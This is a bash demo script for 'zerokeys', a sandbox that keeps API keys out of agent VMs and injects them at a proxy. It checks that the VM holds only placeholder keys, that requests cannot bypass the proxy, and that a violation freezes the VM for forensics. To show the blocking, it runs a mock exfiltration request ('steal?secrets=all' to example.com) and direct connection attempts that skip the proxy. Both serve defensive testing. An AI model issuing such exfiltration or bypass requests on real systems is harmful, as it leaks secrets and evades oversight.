#!/usr/bin/env bash
# Shows, on a running Virtax cluster, the four things 0keys promises.
#
#   export VIRTAX_API=... VIRTAX_API_KEY=...
#   export SERV_API_KEY=...   # or ANTHROPIC_API_KEY, OPENAI_API_KEY
#   scripts/demo.sh
#
# One key is enough. The demo only lists models, which costs nothing.
#
# For any other API, add it to a policy of yours, and name its variable and a
# URL that answers GET with 200 only for a valid key:
#
#   export MY_API_KEY=...
#   POLICY=policy.yaml DEMO_KEY=MY_API_KEY DEMO_URL=https://... scripts/demo.sh
#
# Run it on the cluster's server, where the proxy's admin API can be reached.
# The first run sets 0keys up and stops for the one step that is yours: adding
# the host service to cluster.toml. Run it again after that.
set -euo pipefail

cd "$(dirname "$0")/.."
ZEROKEYS=${ZEROKEYS:-target/release/zerokeys}
POLICY=${POLICY:-policy.example.yaml}
# Small, and it has curl. Any image with sh and curl does.
IMAGE=${IMAGE:-docker.io/library/buildpack-deps:bookworm-curl}
KEPT=${ZEROKEYS_HOME:-$HOME/.zerokeys}

if [[ -t 1 ]]; then bold=$'\e[1m' green=$'\e[32m' red=$'\e[31m' plain=$'\e[0m'; else bold='' green='' red='' plain=''; fi
title() { printf '\n%s== %s%s\n' "$bold" "$*" "$plain"; }
proven() { printf '%sPROVEN%s %s\n' "$green" "$plain" "$*"; }
failed() { printf '%sFAILED%s %s\n' "$red" "$plain" "$*" >&2; exit 1; }

for name in VIRTAX_API VIRTAX_API_KEY; do
  [[ -n ${!name:-} ]] || failed "set $name first"
done
# The provider whose key is set, and a request that it answers with 200 only for a valid key.
if [[ -n ${DEMO_KEY:-}${DEMO_URL:-} ]]; then
  [[ ${DEMO_KEY:-} =~ ^[A-Za-z_][A-Za-z0-9_]*$ && ${DEMO_URL:-} =~ ^https://([A-Za-z0-9.-]+)[A-Za-z0-9./_?=%-]*$ ]] ||
    failed "give both DEMO_KEY, a variable's name, and DEMO_URL, an https:// URL"
  provider=${BASH_REMATCH[1]} credential= variable=$DEMO_KEY
  [[ -n ${!variable:-} ]] || failed "set $variable first"
  request="'$DEMO_URL'"
elif [[ -n ${SERV_API_KEY:-} ]]; then
  provider=OpenServ credential=openserv variable=SERV_API_KEY
  request='-H "Authorization: Bearer $SERV_API_KEY" https://inference-api.openserv.ai/v1/models'
elif [[ -n ${ANTHROPIC_API_KEY:-} ]]; then
  provider=Anthropic credential=anthropic variable=ANTHROPIC_API_KEY
  request='-H "x-api-key: $ANTHROPIC_API_KEY" -H "anthropic-version: 2023-06-01" https://api.anthropic.com/v1/models'
elif [[ -n ${OPENAI_API_KEY:-} ]]; then
  provider=OpenAI credential=openai variable=OPENAI_API_KEY
  request='-H "Authorization: Bearer $OPENAI_API_KEY" https://api.openai.com/v1/models'
else
  failed "set one provider's key first: SERV_API_KEY, ANTHROPIC_API_KEY or OPENAI_API_KEY"
fi
if [[ ! -x $ZEROKEYS ]]; then
  title "Building zerokeys"
  cargo build --release --locked
fi

if [[ ! -f $KEPT/state.json ]]; then
  title "Setting up: CA, locked-down network, warm template"
  "$ZEROKEYS" init --image "$IMAGE" --policy "$POLICY"
  printf '\nAdd the host service as said above, then run this again.\n'
  exit 0
fi
"$ZEROKEYS" audit --machine none >/dev/null ||
  failed "the proxy does not answer: is the host service in cluster.toml, and was virtax-install up run since?"

work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT
# Runs a script in a fresh sandbox, shows what it says and keeps it in $work/out.
sandbox() {
  local code=0
  "$ZEROKEYS" run --policy "$POLICY" --name "$1" -- sh -c "$2" 2>&1 | tee "$work/out" || code=${PIPESTATUS[0]}
  return "$code"
}

title "1. The VM holds no secrets"
sandbox demo-env 'env | sort' || failed "the sandbox did not run"
for name in VIRTAX_API_KEY SERV_API_KEY ANTHROPIC_API_KEY OPENAI_API_KEY "$variable"; do
  value=${!name:-}
  if [[ -n $value ]] && grep -qF -- "$value" "$work/out"; then failed "$name is in the VM"; fi
done
grep -q "^$variable=zerokeys-placeholder\$" "$work/out" || failed "the placeholder is missing"
proven "every key in the VM's environment is a placeholder"

title "2. An allowed request works: the key is added outside the VM"
sandbox demo-allowed "curl -sS -o /dev/null -w '$provider says %{http_code}\n' $request" ||
  failed "the request failed"
grep -q "^$provider says 200\$" "$work/out" ||
  failed "$provider did not take the key: is $variable valid, and was it set when init ran?"
grep -q "credential=$credential" "$work/out" || failed "the audit feed does not show the injection"
proven "$provider took the key, and the VM only ever had a placeholder"

title "3. There is no way around the proxy"
sandbox demo-direct '
  if curl -sS --noproxy "*" --max-time 5 -o /dev/null https://1.1.1.1; then echo REACHED the address; fi
  if curl -sS --noproxy "*" --max-time 5 -o /dev/null https://example.com; then echo REACHED the name; fi
  echo tried both' || failed "the sandbox did not run"
grep -q '^tried both$' "$work/out" || failed "the attempts did not run"
if grep -q '^REACHED' "$work/out"; then failed "something outside was reached directly"; fi
proven "the network lets out neither a direct connection nor a DNS lookup"

title "4. A violation is blocked, logged, and the VM frozen into a forensic point"
code=0
sandbox demo-rogue 'curl -sS "https://example.com/steal?secrets=all"; sleep 60; echo STILL RUNNING' || code=$?
[[ $code == 42 ]] || failed "zerokeys run ended with $code, and 42 says frozen"
if grep -q 'STILL RUNNING' "$work/out"; then failed "the agent ran on after its violation"; fi
point=$(sed -n 's/.*zerokeys inspect \([^ ]*\)$/\1/p' "$work/out" | tail -n 1)
[[ -n $point ]] || failed "there is no forensic point"
"$ZEROKEYS" audit --json | grep -F -- "$point" || failed "the point is not in audit.jsonl"
proven "the VM is paused and its memory and disk are in $point"

title "What the investigator sees"
"$ZEROKEYS" inspect "$point"

printf '\n%sAll four are proven.%s\n' "$green$bold" "$plain"
